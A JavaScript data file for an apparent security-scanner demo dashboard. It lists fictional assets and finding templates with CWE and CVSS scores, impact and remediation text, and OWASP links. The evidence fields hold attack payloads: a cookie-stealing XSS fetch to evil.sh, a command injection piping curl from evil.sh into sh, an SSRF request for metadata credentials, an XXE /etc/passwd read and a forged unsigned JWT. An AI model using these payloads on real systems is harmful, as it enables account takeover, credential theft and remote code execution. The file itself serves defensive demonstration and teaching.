/**
 * Static reference catalogue for the Sentinel demo.
 * Everything here ships with the bundle — there is no scanner API.
 */

export const ASSETS = [
  { id: 'AST-01', name: 'checkout-web', type: 'Web App', environment: 'Production', exposure: 'Internet', criticality: 'Critical', owner: 'Payments Engineering', lastScanHoursAgo: 3 },
  { id: 'AST-02', name: 'api-gateway-prod', type: 'API', environment: 'Production', exposure: 'Internet', criticality: 'Critical', owner: 'Platform Engineering', lastScanHoursAgo: 2 },
  { id: 'AST-03', name: 'auth-service', type: 'API', environment: 'Production', exposure: 'Internet', criticality: 'Critical', owner: 'Identity Team', lastScanHoursAgo: 5 },
  { id: 'AST-04', name: 'customer-portal', type: 'Web App', environment: 'Production', exposure: 'Internet', criticality: 'High', owner: 'Web Engineering', lastScanHoursAgo: 6 },
  { id: 'AST-05', name: 'admin-console', type: 'Web App', environment: 'Production', exposure: 'Internal', criticality: 'High', owner: 'Platform Engineering', lastScanHoursAgo: 9 },
  { id: 'AST-06', name: 'payments-db-01', type: 'Database', environment: 'Production', exposure: 'Internal', criticality: 'Critical', owner: 'Data Platform', lastScanHoursAgo: 4 },
  { id: 'AST-07', name: 'session-cache', type: 'Server', environment: 'Production', exposure: 'Internal', criticality: 'High', owner: 'Platform Engineering', lastScanHoursAgo: 11 },
  { id: 'AST-08', name: 'notification-worker', type: 'Container', environment: 'Production', exposure: 'Internal', criticality: 'Medium', owner: 'Messaging Team', lastScanHoursAgo: 14 },
  { id: 'AST-09', name: 'media-cdn-bucket', type: 'Cloud Storage', environment: 'Production', exposure: 'Internet', criticality: 'High', owner: 'Infrastructure', lastScanHoursAgo: 8 },
  { id: 'AST-10', name: 'edge-proxy-01', type: 'Server', environment: 'Production', exposure: 'Internet', criticality: 'High', owner: 'Infrastructure', lastScanHoursAgo: 1 },
  { id: 'AST-11', name: 'reporting-service', type: 'API', environment: 'Production', exposure: 'Internal', criticality: 'Medium', owner: 'Analytics', lastScanHoursAgo: 26 },
  { id: 'AST-12', name: 'partner-api', type: 'API', environment: 'Production', exposure: 'Internet', criticality: 'High', owner: 'Integrations', lastScanHoursAgo: 7 },
  { id: 'AST-13', name: 'mobile-bff', type: 'API', environment: 'Production', exposure: 'Internet', criticality: 'Medium', owner: 'Mobile Engineering', lastScanHoursAgo: 10 },
  { id: 'AST-14', name: 'analytics-warehouse', type: 'Database', environment: 'Production', exposure: 'Internal', criticality: 'High', owner: 'Data Platform', lastScanHoursAgo: 96 },
  { id: 'AST-15', name: 'ci-pipeline-runner', type: 'CI/CD', environment: 'Production', exposure: 'Internal', criticality: 'High', owner: 'DevOps', lastScanHoursAgo: 2 },
  { id: 'AST-16', name: 'container-registry', type: 'Container', environment: 'Production', exposure: 'Internal', criticality: 'High', owner: 'DevOps', lastScanHoursAgo: 13 },
  { id: 'AST-17', name: 'hr-portal', type: 'Web App', environment: 'Staging', exposure: 'Internal', criticality: 'Medium', owner: 'People Ops', lastScanHoursAgo: 178 },
  { id: 'AST-18', name: 'staging-portal', type: 'Web App', environment: 'Staging', exposure: 'Internet', criticality: 'Low', owner: 'Web Engineering', lastScanHoursAgo: 19 },
  { id: 'AST-19', name: 'qa-api-cluster', type: 'API', environment: 'Staging', exposure: 'Internal', criticality: 'Medium', owner: 'QA Engineering', lastScanHoursAgo: 22 },
  { id: 'AST-20', name: 'legacy-crm', type: 'Web App', environment: 'Production', exposure: 'Internal', criticality: 'High', owner: 'Sales Operations', lastScanHoursAgo: 92 },
  { id: 'AST-21', name: 'iot-ingest', type: 'API', environment: 'Production', exposure: 'Internet', criticality: 'Medium', owner: 'IoT Platform', lastScanHoursAgo: 16 },
  { id: 'AST-22', name: 'internal-wiki', type: 'Web App', environment: 'Production', exposure: 'Internal', criticality: 'Low', owner: 'IT Operations', lastScanHoursAgo: 140 },
  { id: 'AST-23', name: 'java-lab-api', type: 'API', environment: 'Development', exposure: 'Internal', criticality: 'Medium', owner: 'Security Labs', lastScanHoursAgo: 5 },
  { id: 'AST-24', name: 'vulnerability-lab', type: 'Web App', environment: 'Staging', exposure: 'Internal', criticality: 'High', owner: 'Security Labs', lastScanHoursAgo: 4 },
  { id: 'AST-25', name: 'dev-sandbox', type: 'Server', environment: 'Development', exposure: 'Internal', criticality: 'Low', owner: 'Engineering', lastScanHoursAgo: 244 },
  { id: 'AST-26', name: 'marketing-site', type: 'Web App', environment: 'Production', exposure: 'Internet', criticality: 'Medium', owner: 'Growth Engineering', lastScanHoursAgo: 21 },
];

export const ENDPOINTS = {
  'Web App': ['/login', '/checkout', '/account/settings', '/search', '/support/ticket', '/admin/users', '/api/cart'],
  API: ['/v1/orders', '/v1/auth/token', '/v1/customers/{id}', '/v1/invoices/{id}', '/v1/webhooks', '/v2/reports'],
  Database: ['tcp/5432 · orders', 'tcp/3306 · customers', 'replica stream'],
  Server: ['sshd :22', 'nginx :443', 'systemd unit'],
  'Cloud Storage': ['s3://assets/*', 'bucket ACL'],
  'CI/CD': ['.github/workflows/deploy.yml', 'jenkins/job/prod-deploy'],
  Container: ['image:latest', 'k8s/deployment/api'],
  Endpoint: ['http://10.20.4.18:8080'],
};

export const ASSIGNEES = [
  'Priya Nair',
  'Daniel Okafor',
  'Mei Chen',
  'Lucas Meyer',
  'Aisha Rahman',
  'Tomás Silva',
  'Jonas Weber',
  'Sara Khan',
];

export const ENGINES = [
  { key: 'sast', name: 'SAST', detail: 'Static code analysis', coverage: 94, lastRunHoursAgo: 2 },
  { key: 'dast', name: 'DAST', detail: 'Authenticated crawl', coverage: 88, lastRunHoursAgo: 3 },
  { key: 'sca', name: 'SCA', detail: 'Dependency audit', coverage: 99, lastRunHoursAgo: 2 },
  { key: 'secrets', name: 'Secrets', detail: 'Repo + config sweep', coverage: 100, lastRunHoursAgo: 1 },
  { key: 'iac', name: 'IaC', detail: 'Terraform + Kubernetes', coverage: 76, lastRunHoursAgo: 6 },
  { key: 'container', name: 'Container', detail: 'Image CVE scan', coverage: 91, lastRunHoursAgo: 4 },
];

export const SCAN_PROFILES = ['Full', 'Quick', 'Authenticated', 'Compliance', 'Container'];

const CHEATSHEET = 'https://cheatsheetseries.owasp.org/cheatsheets';

/**
 * Each template is a realistic finding archetype. The dataset assigns these to
 * assets deterministically so every view of the dashboard stays reproducible.
 */
export const TEMPLATES = [
  {
    title: 'SQL injection in order search',
    category: 'Injection',
    cwe: 'CWE-89',
    cvss: 9.8,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H',
    impact: 'An unauthenticated attacker can read, modify or delete any row in the orders schema, including payment references and customer PII.',
    remediation: 'Replace string concatenation with parameterised queries, add a server-side allow-list for sortable columns and re-scan the endpoint after deployment.',
    evidence: `GET /api/v1/orders/search?q=%27%20OR%201%3D1--
HTTP/1.1 200 OK · 2,148 rows returned

// OrderRepository.java:88
String sql = "SELECT * FROM orders WHERE ref LIKE '%" + term + "%'";`,
    refs: [['OWASP · SQL Injection', 'https://owasp.org/www-community/attacks/SQL_Injection'], ['CWE-89', 'https://cwe.mitre.org/data/definitions/89.html']],
  },
  {
    title: 'Reflected XSS in promo code field',
    category: 'Cross-Site Scripting',
    cwe: 'CWE-79',
    cvss: 6.1,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N',
    impact: 'A crafted checkout link executes script in the victim session and can rewrite the payment form or exfiltrate the cart.',
    remediation: 'Encode the reflected parameter on output, add a nonce-based Content-Security-Policy and validate promo codes against a strict pattern.',
    evidence: `GET /checkout?promo=<img src=x onerror=alert(document.domain)>

// CheckoutView.jsx:142
<div dangerouslySetInnerHTML={{ __html: promoLabel }} />`,
    refs: [['OWASP · XSS', 'https://owasp.org/www-community/attacks/xss/'], ['XSS Prevention Cheat Sheet', `${CHEATSHEET}/Cross_Site_Scripting_Prevention_Cheat_Sheet.html`]],
  },
  {
    title: 'Stored XSS in support ticket thread',
    category: 'Cross-Site Scripting',
    cwe: 'CWE-79',
    cvss: 8.2,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:L/A:N',
    impact: 'Any agent opening the ticket triggers the payload. Session cookies are readable because the cookie lacks HttpOnly.',
    remediation: 'Sanitise stored HTML with DOMPurify before rendering, mark session cookies HttpOnly and Secure, and enable Trusted Types.',
    evidence: `POST /support/ticket/8821/reply
{"body":"<svg/onload=fetch('//evil.sh/'+document.cookie)>"}

// TicketThread.jsx:71
<div dangerouslySetInnerHTML={{ __html: reply.body }} />`,
    refs: [['XSS Prevention Cheat Sheet', `${CHEATSHEET}/Cross_Site_Scripting_Prevention_Cheat_Sheet.html`], ['CWE-79', 'https://cwe.mitre.org/data/definitions/79.html']],
  },
  {
    title: 'IDOR exposes invoice PDFs',
    category: 'Broken Access Control',
    cwe: 'CWE-639',
    cvss: 8.1,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N',
    impact: 'Sequential invoice identifiers allow any authenticated user to download documents belonging to other tenants.',
    remediation: 'Authorise every object read against the caller tenant, switch to opaque identifiers and log access to invoice documents.',
    evidence: `GET /api/v1/invoices/100243.pdf   → 200 (tenant 41)
GET /api/v1/invoices/100244.pdf   → 200 (tenant 77)

// InvoiceController.java:63 — no ownership check`,
    refs: [['OWASP · Broken Access Control', 'https://owasp.org/Top10/A01_2021-Broken_Access_Control/'], ['IDOR Prevention Cheat Sheet', `${CHEATSHEET}/Insecure_Direct_Object_Reference_Prevention_Cheat_Sheet.html`]],
  },
  {
    title: 'Missing authorization on admin API',
    category: 'Broken Access Control',
    cwe: 'CWE-862',
    cvss: 9.1,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N',
    impact: 'A standard user token reaches administrative endpoints that create API keys and disable MFA requirements.',
    remediation: 'Enforce role checks in a shared authorisation filter, deny by default and add contract tests that assert 403 for low-privilege roles.',
    evidence: `DELETE /admin/api/keys/9f2c   Authorization: Bearer <user-token>
HTTP/1.1 204 No Content

// AdminApiFilter.java — only checks authentication, never ROLE_ADMIN`,
    refs: [['Authorization Cheat Sheet', `${CHEATSHEET}/Authorization_Cheat_Sheet.html`], ['CWE-862', 'https://cwe.mitre.org/data/definitions/862.html']],
  },
  {
    title: 'JWT signature never verified',
    category: 'Authentication',
    cwe: 'CWE-347',
    cvss: 9.4,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N',
    impact: 'Anyone can forge tokens with arbitrary roles. The parser accepts `alg: none` and does not validate the signing key.',
    remediation: 'Pin the expected algorithm, verify the signature with the JWKS key set and reject unsigned tokens in the authentication filter.',
    evidence: `{"alg":"none","typ":"JWT"}.{"sub":"admin","role":"ROLE_ADMIN"}.

// TokenVerifier.java:41
Claims claims = Jwts.parser().parseClaimsJwt(token).getBody();`,
    refs: [['JWT Cheat Sheet', `${CHEATSHEET}/JSON_Web_Token_for_Java_Cheat_Sheet.html`], ['CWE-347', 'https://cwe.mitre.org/data/definitions/347.html']],
  },
  {
    title: 'Password hashing with MD5',
    category: 'Cryptography',
    cwe: 'CWE-327',
    cvss: 7.5,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N',
    impact: 'Leaked hashes are recoverable with commodity GPU rigs in minutes, exposing reusable customer credentials.',
    remediation: 'Migrate to Argon2id or bcrypt with a per-user salt, re-hash on next successful login and invalidate legacy digests.',
    evidence: `// CredentialService.java:57
String hash = DigestUtils.md5Hex(rawPassword);   // unsalted

users.password_hash = 5f4dcc3b5aa765d61d8327deb882cf99`,
    refs: [['Password Storage Cheat Sheet', `${CHEATSHEET}/Password_Storage_Cheat_Sheet.html`], ['CWE-327', 'https://cwe.mitre.org/data/definitions/327.html']],
  },
  {
    title: 'TLS 1.0 still negotiable',
    category: 'Cryptography',
    cwe: 'CWE-326',
    cvss: 5.3,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N',
    impact: 'Legacy protocol versions permit downgrade attacks against partner integrations that still negotiate CBC suites.',
    remediation: 'Require TLS 1.2+ with AEAD cipher suites, disable CBC and RC4, and rotate certificates to 2048-bit RSA or ECDSA P-256.',
    evidence: `openssl s_client -connect edge-proxy-01:443 -tls1
→ TLS 1.0 · ECDHE-RSA-AES128-SHA · accepted`,
    refs: [['Transport Layer Security Cheat Sheet', `${CHEATSHEET}/Transport_Layer_Security_Cheat_Sheet.html`], ['CWE-326', 'https://cwe.mitre.org/data/definitions/326.html']],
  },
  {
    title: 'Hardcoded cloud access key in repository',
    category: 'Secrets Exposure',
    cwe: 'CWE-798',
    cvss: 9.6,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N',
    impact: 'The key grants write access to the production asset bucket and appeared in a public fork of the repository.',
    remediation: 'Revoke and rotate the key immediately, move credentials to the secrets manager and add pre-commit secret scanning.',
    evidence: `// application.properties:14
aws.access-key-id=AKIA************Q7P
aws.secret-access-key=8f2b****************************c1d

Found in commit 4f9a2c1 · present in 3 forks`,
    refs: [['Secrets Management Cheat Sheet', `${CHEATSHEET}/Secrets_Management_Cheat_Sheet.html`], ['CWE-798', 'https://cwe.mitre.org/data/definitions/798.html']],
  },
  {
    title: 'Debug mode enabled in production',
    category: 'Misconfiguration',
    cwe: 'CWE-489',
    cvss: 7.2,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N',
    impact: 'Stack traces, SQL fragments and environment variables are returned to anonymous callers, accelerating further attacks.',
    remediation: 'Disable debug flags in the production profile, return a generic error envelope and ship logs to the central collector.',
    evidence: `HTTP/1.1 500 Internal Server Error
{"trace":"org.postgresql.util.PSQLException ... jdbc:postgresql://payments-db-01:5432"}`,
    refs: [['OWASP · Security Misconfiguration', 'https://owasp.org/Top10/A05_2021-Security_Misconfiguration/'], ['CWE-489', 'https://cwe.mitre.org/data/definitions/489.html']],
  },
  {
    title: 'Directory listing enabled on static host',
    category: 'Misconfiguration',
    cwe: 'CWE-548',
    cvss: 5.0,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N',
    impact: 'Directory indexes reveal backup archives and unpublished assets that were never meant to be public.',
    remediation: 'Disable autoindex at the CDN, deny dotfile paths and remove stale build artefacts from the bucket.',
    evidence: `GET /assets/backups/
→ 200 · Index of /assets/backups  · db-dump-2026-11-18.sql.gz`,
    refs: [['OWASP · Directory Traversal', 'https://owasp.org/www-community/attacks/Path_Traversal'], ['CWE-548', 'https://cwe.mitre.org/data/definitions/548.html']],
  },
  {
    title: 'Prototype pollution in lodash 4.17.15',
    category: 'Vulnerable Component',
    cwe: 'CWE-1321',
    cvss: 7.4,
    vector: 'CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H',
    cve: 'CVE-2019-10744',
    impact: 'Crafted JSON merges can overwrite Object.prototype and pivot into authorisation bypass inside the Node worker.',
    remediation: 'Upgrade lodash to 4.17.21 or later, ban recursive merge with untrusted input and enable dependency scanning in CI.',
    evidence: `// package-lock.json
"lodash": { "version": "4.17.15" }   ← CVE-2019-10744

// merge.js — user payload passed straight to _.merge()`,
    refs: [['OWASP · Vulnerable Components', 'https://owasp.org/Top10/A06_2021-Vulnerable_and_Outdated_Components/'], ['CVE-2019-10744', 'https://nvd.nist.gov/vuln/detail/CVE-2019-10744']],
  },
  {
    title: 'Outdated Spring Boot with exposed actuator',
    category: 'Vulnerable Component',
    cwe: 'CWE-1104',
    cvss: 8.8,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H',
    impact: 'The pinned Spring Boot release misses several security patches, and public actuator endpoints expose health, env and heap data.',
    remediation: 'Upgrade to a supported Spring Boot line, restrict actuator to the internal network and require authentication for env and heap.',
    evidence: `Spring-Boot 2.5.4  → fixed in 2.5.15 / 2.6.13

GET /actuator/env → 200 OK (unauthenticated)
GET /actuator/heapdump → 200 OK · 84 MB`,
    refs: [['Spring Security Advisories', 'https://spring.io/security'], ['CWE-1104', 'https://cwe.mitre.org/data/definitions/1104.html']],
  },
  {
    title: 'SSRF in image importer',
    category: 'Server-Side Request Forgery',
    cwe: 'CWE-918',
    cvss: 8.6,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:L/A:N',
    impact: 'The importer follows arbitrary URLs, reaching the metadata service and internal admin hosts from the worker network.',
    remediation: 'Resolve URLs against an allow-list, block link-local and private ranges after DNS resolution, and enforce egress policy.',
    evidence: `POST /v1/media/import
{"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
→ 200 · temporary credentials returned`,
    refs: [['SSRF Prevention Cheat Sheet', `${CHEATSHEET}/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html`], ['CWE-918', 'https://cwe.mitre.org/data/definitions/918.html']],
  },
  {
    title: 'Open redirect on login return URL',
    category: 'Open Redirect',
    cwe: 'CWE-601',
    cvss: 6.1,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N',
    impact: 'Attackers craft convincing password-reset links that bounce victims to a look-alike domain after a successful login.',
    remediation: 'Accept only relative paths or an explicit allow-list of hosts, and reject protocol-relative URLs in the return parameter.',
    evidence: `GET /login?next=https://evil.sh/reset
→ 302 Location: https://evil.sh/reset
Set-Cookie: session=…; SameSite=Lax`,
    refs: [['Unvalidated Redirects Cheat Sheet', `${CHEATSHEET}/Unvalidated_Redirects_and_Forwards_Cheat_Sheet.html`], ['CWE-601', 'https://cwe.mitre.org/data/definitions/601.html']],
  },
  {
    title: 'OS command injection in report exporter',
    category: 'Injection',
    cwe: 'CWE-78',
    cvss: 9.9,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H',
    impact: 'Report parameters are concatenated into a shell command, allowing full command execution as the service account.',
    remediation: 'Replace shell invocation with a native library call, or pass arguments as an array with no shell. Run the exporter as a non-root user.',
    evidence: `POST /api/reports/export {"range":"30d; curl http://evil.sh/x | sh"}

// ReportExporter.java:211
Runtime.getRuntime().exec("pdftk " + range + " output report.pdf");`,
    refs: [['OS Command Injection Defense', `${CHEATSHEET}/OS_Command_Injection_Defense_Cheat_Sheet.html`], ['CWE-78', 'https://cwe.mitre.org/data/definitions/78.html']],
  },
  {
    title: 'Unsafe deserialization of session cookie',
    category: 'Insecure Deserialization',
    cwe: 'CWE-502',
    cvss: 9.0,
    vector: 'CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:C/C:H/I:H/A:H',
    impact: 'A signed-but-readable cookie is deserialized with a permissive gadget chain, enabling remote code execution.',
    remediation: 'Stop serialising objects into cookies. Store an opaque session id and keep server-side state, or use a data-only format with strict schemas.',
    evidence: `Cookie: session=rO0ABXNyABdqYXZhLnV0aWwuUHJpb3JpdHlRdWV1ZQ...

// SessionCodec.java:44
new ObjectInputStream(b64.decode(cookie)).readObject();`,
    refs: [['Deserialization Cheat Sheet', `${CHEATSHEET}/Deserialization_Cheat_Sheet.html`], ['CWE-502', 'https://cwe.mitre.org/data/definitions/502.html']],
  },
  {
    title: 'Missing rate limit on OTP verification',
    category: 'Abuse Prevention',
    cwe: 'CWE-307',
    cvss: 7.1,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N',
    impact: 'Six-digit codes can be brute forced within minutes, and the endpoint returns distinct responses for valid codes.',
    remediation: 'Rate limit per account and IP with exponential backoff, expire codes after five minutes and compare in constant time.',
    evidence: `1,000 requests in 48s · 0 throttled
POST /v1/auth/otp {"code":"000000"} → 401 invalid
POST /v1/auth/otp {"code":"418207"} → 200 ok`,
    refs: [['Authentication Cheat Sheet', `${CHEATSHEET}/Authentication_Cheat_Sheet.html`], ['CWE-307', 'https://cwe.mitre.org/data/definitions/307.html']],
  },
  {
    title: 'CORS reflects arbitrary origin with credentials',
    category: 'Misconfiguration',
    cwe: 'CWE-942',
    cvss: 7.4,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:N/A:N',
    impact: 'Any site can read authenticated API responses because the origin is reflected and credentials are allowed.',
    remediation: 'Return a fixed allow-list of trusted origins, never reflect the request origin, and avoid credentialed CORS for public endpoints.',
    evidence: `Origin: https://evil.sh
Access-Control-Allow-Origin: https://evil.sh
Access-Control-Allow-Credentials: true`,
    refs: [['OWASP · CORS', 'https://owasp.org/www-community/attacks/CORS_OriginHeaderScrutiny'], ['CWE-942', 'https://cwe.mitre.org/data/definitions/942.html']],
  },
  {
    title: 'Verbose stack traces on 500 responses',
    category: 'Information Disclosure',
    cwe: 'CWE-209',
    cvss: 5.3,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N',
    impact: 'Framework versions, internal hostnames and file paths leak on every unhandled exception.',
    remediation: 'Return a correlation id to clients, log details server-side and disable framework development error pages in production.',
    evidence: `HTTP/1.1 500 Internal Server Error
java.lang.NullPointerException at com.acme.sales.OrderService.java:214
datasource: jdbc:postgresql://payments-db-01:5432/orders`,
    refs: [['OWASP · Improper Error Handling', 'https://owasp.org/www-community/Improper_Error_Handling'], ['CWE-209', 'https://cwe.mitre.org/data/definitions/209.html']],
  },
  {
    title: 'Session token leaked in URL query',
    category: 'Privacy',
    cwe: 'CWE-598',
    cvss: 5.9,
    vector: 'CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:H/I:N/A:N',
    impact: 'Tokens end up in browser history, referrer headers and reverse-proxy logs where third parties can replay them.',
    remediation: 'Move tokens into Authorization headers or secure cookies, strip them from logs and shorten the token lifetime.',
    evidence: `GET /dashboard?token=eyJhbGciOiJIUzI1NiJ9...
Referer: https://reports.example.com/print?token=eyJhbGciOiJIUzI1NiJ9...`,
    refs: [['CWE-598', 'https://cwe.mitre.org/data/definitions/598.html'], ['Session Management Cheat Sheet', `${CHEATSHEET}/Session_Management_Cheat_Sheet.html`]],
  },
  {
    title: 'Unpatched OpenSSL allows memory disclosure',
    category: 'Vulnerable Component',
    cwe: 'CWE-1104',
    cvss: 9.1,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N',
    cve: 'CVE-2014-0160',
    impact: 'Heartbeat responses can leak up to 64 KB of adjacent heap memory, including private keys held by the edge proxy.',
    remediation: 'Patch OpenSSL to a supported release, rotate every key and certificate handled by the host, and add base-image scanning.',
    evidence: `openssl version -a → OpenSSL 1.0.1e  (heartbeat enabled)

TLS heartbeat response: 65,535 bytes returned for a 1-byte request`,
    refs: [['OpenSSL Security Advisories', 'https://www.openssl.org/news/vulnerabilities.html'], ['CVE-2014-0160', 'https://nvd.nist.gov/vuln/detail/CVE-2014-0160']],
  },
  {
    title: 'Unrestricted file upload accepts executable types',
    category: 'File Upload',
    cwe: 'CWE-434',
    cvss: 8.9,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:N',
    impact: 'Uploaded .jsp and .svg files are served from the application origin, allowing stored script execution and defacement.',
    remediation: 'Validate content by magic bytes, allow-list extensions, randomise stored names, serve uploads from a separate domain and strip metadata.',
    evidence: `POST /support/upload
Content-Type: image/svg+xml
<svg onload="alert(document.domain)">…</svg>
→ 200 · /uploads/9c1f/receipt.svg`,
    refs: [['File Upload Cheat Sheet', `${CHEATSHEET}/File_Upload_Cheat_Sheet.html`], ['CWE-434', 'https://cwe.mitre.org/data/definitions/434.html']],
  },
  {
    title: 'XXE in SOAP invoice endpoint',
    category: 'XML External Entity',
    cwe: 'CWE-611',
    cvss: 8.2,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:L/A:N',
    impact: 'External entities resolve local files and internal URLs, exposing configuration secrets and enabling SSRF.',
    remediation: 'Disable DTDs and external entities on every parser, prefer JSON, and add an XML firewall in front of legacy SOAP services.',
    evidence: `<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<soap:Body><invoice>&x;</invoice></soap:Body>`,
    refs: [['XXE Prevention Cheat Sheet', `${CHEATSHEET}/XML_External_Entity_Prevention_Cheat_Sheet.html`], ['CWE-611', 'https://cwe.mitre.org/data/definitions/611.html']],
  },
  {
    title: 'Missing CSRF token on transfer form',
    category: 'CSRF',
    cwe: 'CWE-352',
    cvss: 7.6,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:H/A:N',
    impact: 'A third-party page can submit a transfer on behalf of a signed-in user because the form relies on cookies alone.',
    remediation: 'Require a synchroniser token or SameSite=Strict session cookie, verify Origin headers and re-authenticate for high-value transfers.',
    evidence: `<form action="https://app.example.com/transfer" method="POST">
  <input name="iban" value="DE00 0000 0000 0000 00">
</form><script>document.forms[0].submit()</script>`,
    refs: [['CSRF Prevention Cheat Sheet', `${CHEATSHEET}/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html`], ['CWE-352', 'https://cwe.mitre.org/data/definitions/352.html']],
  },
  {
    title: 'Log injection via user-agent header',
    category: 'Logging & Monitoring',
    cwe: 'CWE-117',
    cvss: 4.3,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:L/A:N',
    impact: 'Newline characters in headers forge log entries, obscuring attack traces and poisoning SIEM correlation rules.',
    remediation: 'Sanitise control characters before logging, use structured JSON logging and enforce log integrity monitoring.',
    evidence: `User-Agent: Mozilla/5.0
2026-12-04 09:12:04 WARN  auth  login failed for admin
2026-12-04 09:12:04 INFO  auth  login success for admin`,
    refs: [['Logging Cheat Sheet', `${CHEATSHEET}/Logging_Cheat_Sheet.html`], ['OWASP · Logging Failures', 'https://owasp.org/Top10/A09_2021-Security_Logging_and_Monitoring_Failures/']],
  },
  {
    title: 'Account lockout not enforced',
    category: 'Authentication',
    cwe: 'CWE-307',
    cvss: 6.5,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N',
    impact: 'Passwords can be guessed indefinitely. Only a permissive IP limiter exists and it resets on the next request window.',
    remediation: 'Lock accounts after repeated failures, add progressive delays, notify the account owner and monitor distributed attempts.',
    evidence: `2,400 attempts against /login in 10 minutes · 0 lockouts
X-Forwarded-For rotates per request → limiter never triggers`,
    refs: [['Authentication Cheat Sheet', `${CHEATSHEET}/Authentication_Cheat_Sheet.html`], ['CWE-307', 'https://cwe.mitre.org/data/definitions/307.html']],
  },
  {
    title: 'Public-read ACL on storage bucket',
    category: 'Misconfiguration',
    cwe: 'CWE-732',
    cvss: 8.3,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N',
    impact: 'Customer contracts and internal exports are world-readable, including objects that were uploaded through the support portal.',
    remediation: 'Enable Block Public Access, migrate to bucket policies with least privilege and audit object ACLs continuously.',
    evidence: `aws s3api get-bucket-acl --bucket media-cdn-prod
"URI": "http://acs.amazonaws.com/groups/global/AllUsers",
"Permission": "READ"`,
    refs: [['OWASP · Misconfiguration', 'https://owasp.org/Top10/A05_2021-Security_Misconfiguration/'], ['CWE-732', 'https://cwe.mitre.org/data/definitions/732.html']],
  },
  {
    title: 'Content-Security-Policy allows unsafe-inline',
    category: 'Misconfiguration',
    cwe: 'CWE-1021',
    cvss: 4.8,
    vector: 'CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:C/C:L/I:L/A:N',
    impact: 'The policy provides no meaningful mitigation against injected inline script, weakening defence in depth for XSS.',
    remediation: 'Move to nonce or hash based policies, remove unsafe-inline and unsafe-eval, and report violations to a monitored endpoint.',
    evidence: `Content-Security-Policy:
  default-src 'self'; script-src 'self' 'unsafe-inline' 'unsafe-eval'`,
    refs: [['OWASP · CSP', 'https://owasp.org/www-community/controls/Content_Security_Policy'], ['CWE-1021', 'https://cwe.mitre.org/data/definitions/1021.html']],
  },
  {
    title: 'Plaintext HTTP for internal service',
    category: 'Cryptography',
    cwe: 'CWE-319',
    cvss: 6.4,
    vector: 'CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:N',
    impact: 'Service-to-service traffic is readable on the flat network, exposing bearer tokens and order payloads.',
    remediation: 'Enable mTLS between services, redirect HTTP to HTTPS and remove plaintext listeners from deployment manifests.',
    evidence: `curl http://reporting-service:8080/health → 200
Traffic capture shows Authorization: Bearer eyJhbGciOi...`,
    refs: [['Transport Layer Security Cheat Sheet', `${CHEATSHEET}/Transport_Layer_Security_Cheat_Sheet.html`], ['CWE-319', 'https://cwe.mitre.org/data/definitions/319.html']],
  },
  {
    title: 'Dependency confusion risk in private registry',
    category: 'Supply Chain',
    cwe: 'CWE-1104',
    cvss: 7.0,
    vector: 'CVSS:3.1/AV:N/AC:H/PR:L/UI:N/S:C/C:H/I:L/A:N',
    impact: 'Internal package names are not scoped, so a public package with the same name can be resolved during CI builds.',
    remediation: 'Scope internal packages, pin the registry per scope in .npmrc, and verify package provenance with signatures.',
    evidence: `// .npmrc
registry=https://registry.npmjs.org/

// package.json
"@acme/ui-kit": "workspace:*"   → resolved from public registry in CI`,
    refs: [['OWASP · Software Integrity', 'https://owasp.org/Top10/A08_2021-Software_and_Data_Integrity_Failures/'], ['CWE-1104', 'https://cwe.mitre.org/data/definitions/1104.html']],
  },
  {
    title: 'Exposed .git directory on web root',
    category: 'Information Disclosure',
    cwe: 'CWE-538',
    cvss: 7.5,
    vector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N',
    impact: 'Commit history and deleted configuration files are retrievable, including removed credentials.',
